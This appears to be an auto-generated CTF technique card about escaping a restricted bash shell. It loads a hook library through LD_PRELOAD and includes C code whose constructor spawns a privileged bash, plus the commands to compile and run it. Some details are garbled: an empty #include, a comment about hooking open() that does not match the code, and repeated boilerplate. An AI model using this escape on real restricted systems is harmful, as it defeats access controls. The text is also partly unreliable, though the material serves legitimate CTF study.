# CTF Misc - Bash Jails & Restricted Shells - LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D1E88C445FDF68C`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/bashjails.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#ld-preload-hook-via-rbash-allowed-variable-set-otw-advent-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Skills
**Difficulty:** 

## Description

rbash blocks path arguments but still allows VAR=value command prefixes on invocations of permitted binaries. Upload a shared object encoding a libc hook, then export LD_PRELOAD=./hook.so before any command in the allowlist (cat, ls, id). The hook runs on every libc symbol call from the allowed binary.

## Concept

Apply the documented LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- rbash blocks path arguments but still allows VAR=value command prefixes on invocations of permitted binaries. Upload a shared object encoding a libc hook, then export LD_PRELOAD=./
- LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)

## Phases

### analysis: Recognize LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)

rbash blocks path arguments but still allows VAR=value command prefixes on invocations of permitted binaries. Upload a shared object encoding a libc hook, then export LD_PRELOAD=./hook.so before any command in the allowlist (cat, ls, id). The hook runs on every libc symbol call from the allowed binary.

### exploitation: LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)

Apply the documented ld preload hook via rbash-allowed variable set (otw advent 2018) technique with challenge-specific parameters and inspect the result.

```c
// hook.c — hijacks open()
#include 
__attribute__((constructor))
void init(void) { system("/bin/bash -p -c 'cat /flag'"); }
```

### analysis: LD PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018) (implementation 2)

Apply the documented ld preload hook via rbash-allowed variable set (otw advent 2018) technique with challenge-specific parameters and inspect the result.

```bash
gcc -shared -fPIC hook.c -o /tmp/hook.so
LD_PRELOAD=/tmp/hook.so cat   # constructor runs before cat
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/bashjails.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#ld-preload-hook-via-rbash-allowed-variable-set-otw-advent-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
